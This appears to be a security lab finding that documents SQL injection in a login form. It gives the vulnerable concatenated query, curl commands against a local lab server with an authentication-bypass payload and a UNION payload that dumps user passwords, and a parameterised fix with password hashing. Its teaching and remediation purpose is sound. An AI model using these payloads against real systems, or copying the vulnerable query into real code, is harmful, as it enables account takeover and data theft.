# 01 — SQL injection in the login form

| | |
| --- | --- |
| Severity | Critical |
| CVSS 3.1 | 9.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| CWE | CWE-89 Improper Neutralization of Special Elements used in an SQL Command |
| Route | `POST /sqli/` |
| Code | `app/vulnerabilities/sqli.py` |

## Description

The login handler builds the SQL statement by string concatenation:

```python
query = f"SELECT id, username, role, email FROM users WHERE username = '{username}' AND password = '{password}'"
rows = get_db().execute(query).fetchall()
```

Nothing separates the data from the syntax, so the input becomes part of the query. The result is authentication bypass and, with a different payload, full read access to every table the connection can see.

## Exploitation

Log in without knowing any password.

```bash
curl -s -X POST http://127.0.0.1:5000/sqli/ \
  -d "username=' OR '1'='1' -- " \
  -d "password=anything"
```

The query becomes:

```sql
SELECT id, username, role, email FROM users WHERE username = '' OR '1'='1' -- ' AND password = 'anything'
```

`--` comments out the password check and the first row returned is the admin account.

Data exfiltration with a UNION payload:

```bash
curl -s -X POST http://127.0.0.1:5000/sqli/ \
  -d "username=' UNION SELECT id, username, password, email FROM users -- " \
  -d "password=x"
```

## Evidence

![SQL injection bypass](screenshots/01-sqli.png)

The response prints the executed query and the rows it returned, including `admin@lab.local`, and the session is signed in as admin.

## Impact

- Complete authentication bypass.
- Read access to every table in the database (users, invoices, card last four digits).
- On a database user with write permissions, data modification and deletion.

## Fix

Pass the values as bound parameters so the driver keeps data and syntax apart:

```python
row = get_db().execute(
    "SELECT id, username, role, email FROM users WHERE username = ? AND password = ?",
    (username, password),
).fetchone()
```

The lab also stores plaintext passwords, which turns any read into a credential leak. Real code hashes with a slow KDF:

```python
from werkzeug.security import check_password_hash

row = get_db().execute("SELECT * FROM users WHERE username = ?", (username,)).fetchone()
if row and check_password_hash(row["password_hash"], password):
    login_user(row)
```

## References

- OWASP Top 10 2021 — A03 Injection
- CWE-89
